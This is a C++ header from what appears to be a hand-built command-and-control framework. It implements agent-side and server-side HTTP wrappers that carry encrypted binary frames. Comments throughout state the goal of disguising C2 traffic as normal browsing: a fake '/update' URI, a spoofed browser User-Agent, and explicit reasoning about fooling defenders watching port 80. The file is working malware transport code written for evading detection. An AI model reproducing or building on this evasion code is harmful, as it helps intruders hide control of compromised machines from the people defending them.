// shared/http.h
// Minimal HTTP/1.1 request and response handling.
// Wraps our encrypted TLV frames inside HTTP so traffic looks like web traffic.
// No external dependencies — hand-rolled parser handles exactly what we generate.

// shared/http.h
#pragma once

#include <cstdio>
#include <cstring>
#include <cstdlib>
#include <cstdint>
#include "protocol.h"   // for MAX_PAYLOAD, MsgType

#ifdef _WIN32
  #include <winsock2.h>
  using socket_t = SOCKET;
#else
  #include <sys/socket.h>
  using socket_t = int;
#endif

bool send_all(socket_t sock, const void* buf, size_t len);
bool recv_all(socket_t sock, void* buf, size_t len);



// ── Config ────────────────────────────────────────────────────────────────────
static const char* HTTP_HOST = "127.0.0.1";  // Host header value
static const char* HTTP_URI  = "/update";     // URI — looks like an update check
static const char* HTTP_UA   = "Mozilla/5.0 (Windows NT 10.0; Win64; x64)";
// User-Agent string — impersonating a real browser makes traffic blend in
// A defender seeing this UA on port 80 thinks "web browser", not "C2 agent"

// ── http_send_request ─────────────────────────────────────────────────────────
// Sends an HTTP POST request with `body` as the binary payload.
// Returns true on success.
inline bool http_send_request(socket_t sock, const void* body, uint32_t body_len) {
    // Build the HTTP headers as a string
    // snprintf writes at most sizeof(headers) bytes — no buffer overflow
    char headers[512];
    int header_len = snprintf(headers, sizeof(headers),
        "POST %s HTTP/1.1\r\n"
        "Host: %s\r\n"
        "User-Agent: %s\r\n"
        "Content-Type: application/octet-stream\r\n"
        "Content-Length: %u\r\n"
        "Connection: close\r\n"
        "\r\n",                // blank line — end of headers
        HTTP_URI,
        HTTP_HOST,
        HTTP_UA,
        body_len
    );

    if (header_len <= 0 || header_len >= (int)sizeof(headers)) {
        printf("[!] http_send_request: header too long\n");
        return false;
    }

    // Send headers first — they are plain ASCII text
    if (!send_all(sock, headers, (size_t)header_len)) return false;

    // Send binary body — the encrypted TLV frame
    if (body_len > 0) {
        if (!send_all(sock, body, body_len)) return false;
    }
    return true;
}

// ── http_recv_request ─────────────────────────────────────────────────────────
// SERVER SIDE — reads an HTTP POST request from the socket.
// Skips headers, extracts Content-Length, reads exactly that many body bytes.
// Returns heap-allocated body in out_buf (caller must delete[]).
// Returns false on error.
inline bool http_recv_request(socket_t sock, uint8_t*& out_buf, uint32_t& out_len) {
    // Read headers one byte at a time until we see \r\n\r\n
    // We also scan for Content-Length while reading
    char headers[2048] = {0};
    int  hdr_pos = 0;

    while (hdr_pos < (int)sizeof(headers) - 1) {
        char c;
        if (!recv_all(sock, &c, 1)) return false;
        headers[hdr_pos++] = c;

        // Check for end-of-headers marker \r\n\r\n
        if (hdr_pos >= 4 &&
            headers[hdr_pos-4] == '\r' &&
            headers[hdr_pos-3] == '\n' &&
            headers[hdr_pos-2] == '\r' &&
            headers[hdr_pos-1] == '\n') {
            break;  // found the blank line — headers are complete
        }
    }

    // Find Content-Length in the headers we just read
    // strstr searches for the substring "Content-Length: " in headers
    const char* cl = strstr(headers, "Content-Length: ");
    if (!cl) {
        printf("[!] http_recv_request: no Content-Length\n");
        return false;
    }

    // atoi converts the ASCII number after "Content-Length: " to an int
    // cl + 16 skips past the "Content-Length: " prefix (16 characters)
    out_len = (uint32_t)atoi(cl + 16);

    if (out_len == 0 || out_len > MAX_PAYLOAD) {
        printf("[!] http_recv_request: bad Content-Length %u\n", out_len);
        return false;
    }

    // Allocate and read exactly Content-Length bytes — that's our TLV frame
    out_buf = new uint8_t[out_len];
    if (!recv_all(sock, out_buf, out_len)) {
        delete[] out_buf;
        out_buf = nullptr;
        return false;
    }
    return true;
}

// ── http_send_response ────────────────────────────────────────────────────────
// SERVER SIDE — sends an HTTP 200 response with `body` as the binary payload.
inline bool http_send_response(socket_t sock, const void* body, uint32_t body_len) {
    char headers[256];
    int header_len = snprintf(headers, sizeof(headers),
        "HTTP/1.1 200 OK\r\n"
        "Content-Type: application/octet-stream\r\n"
        "Content-Length: %u\r\n"
        "Connection: close\r\n"
        "\r\n",
        body_len
    );

    if (header_len <= 0 || header_len >= (int)sizeof(headers)) return false;
    if (!send_all(sock, headers, (size_t)header_len)) return false;
    if (body_len > 0) {
        if (!send_all(sock, body, body_len)) return false;
    }
    return true;
}

// ── http_recv_response ────────────────────────────────────────────────────────
// AGENT SIDE — reads an HTTP response, extracts body.
// Returns heap-allocated body in out_buf (caller must delete[]).
inline bool http_recv_response(socket_t sock, uint8_t*& out_buf, uint32_t& out_len) {
    // Same header reading loop as http_recv_request
    char headers[2048] = {0};
    int  hdr_pos = 0;

    while (hdr_pos < (int)sizeof(headers) - 1) {
        char c;
        if (!recv_all(sock, &c, 1)) return false;
        headers[hdr_pos++] = c;

        if (hdr_pos >= 4 &&
            headers[hdr_pos-4] == '\r' &&
            headers[hdr_pos-3] == '\n' &&
            headers[hdr_pos-2] == '\r' &&
            headers[hdr_pos-1] == '\n') {
            break;
        }
    }

    // Check status line — first 15 chars should be "HTTP/1.1 200 OK"
    if (strncmp(headers, "HTTP/1.1 200", 12) != 0) {
        printf("[!] http_recv_response: non-200 status\n");
        return false;
    }

    // Extract Content-Length
    const char* cl = strstr(headers, "Content-Length: ");
    if (!cl) {
        printf("[!] http_recv_response: no Content-Length\n");
        return false;
    }
    out_len = (uint32_t)atoi(cl + 16);

    if (out_len == 0 || out_len > MAX_PAYLOAD) return false;

    out_buf = new uint8_t[out_len];
    if (!recv_all(sock, out_buf, out_len)) {
        delete[] out_buf;
        out_buf = nullptr;
        return false;
    }
    return true;
}